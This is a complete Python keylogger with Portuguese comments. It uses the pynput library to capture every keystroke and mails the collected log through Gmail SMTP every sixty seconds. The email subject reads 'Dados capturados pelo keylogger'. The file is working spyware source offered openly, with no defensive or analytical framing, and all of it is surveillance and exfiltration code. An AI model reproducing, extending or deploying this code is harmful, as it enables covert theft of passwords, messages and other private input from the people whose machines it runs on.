import os
import smtplib
import threading
from email.mime.text import MIMEText
from pynput import keyboard

# CONFIGURAÇÕES DE E-MAIL (prefira variáveis de ambiente no seu PC)
EMAIL_ORIGEM = os.getenv("EMAIL_ORIGEM", "email@gmail.com")
EMAIL_DESTINO = os.getenv("EMAIL_DESTINO", "email@gmail.com")
SENHA_EMAIL = os.getenv("SENHA_EMAIL", "")

INTERVALO_SEGUNDOS = 60
log = ""
lock = threading.Lock()
timer = None
parar_evento = threading.Event()


def enviar_email():
    global log, timer

    if parar_evento.is_set():
        return

    with lock:
        conteudo = log
        log = ""

    if conteudo and SENHA_EMAIL:
        msg = MIMEText(conteudo, _charset="utf-8")
        msg["Subject"] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            with smtplib.SMTP("smtp.gmail.com", 587, timeout=15) as server:
                server.starttls()
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
        except Exception as e:
            print("Erro ao enviar:", e)
            # Reaproveita o conteúdo se falhar o envio
            with lock:
                log = conteudo + log

    timer = threading.Timer(INTERVALO_SEGUNDOS, enviar_email)
    timer.daemon = True
    timer.start()


def on_press(key):
    global log

    with lock:
        try:
            if key.char is not None:
                log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.tab:
                log += "\t"
            elif key == keyboard.Key.backspace:
                log += "[<]"
            else:
                pass  # Ignorar control, shift, etc.


def main():
    global timer
    timer = threading.Timer(INTERVALO_SEGUNDOS, enviar_email)
    timer.daemon = True
    timer.start()

    try:
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    finally:
        parar_evento.set()
        if timer is not None:
            timer.cancel()


if __name__ == "__main__":
    main()
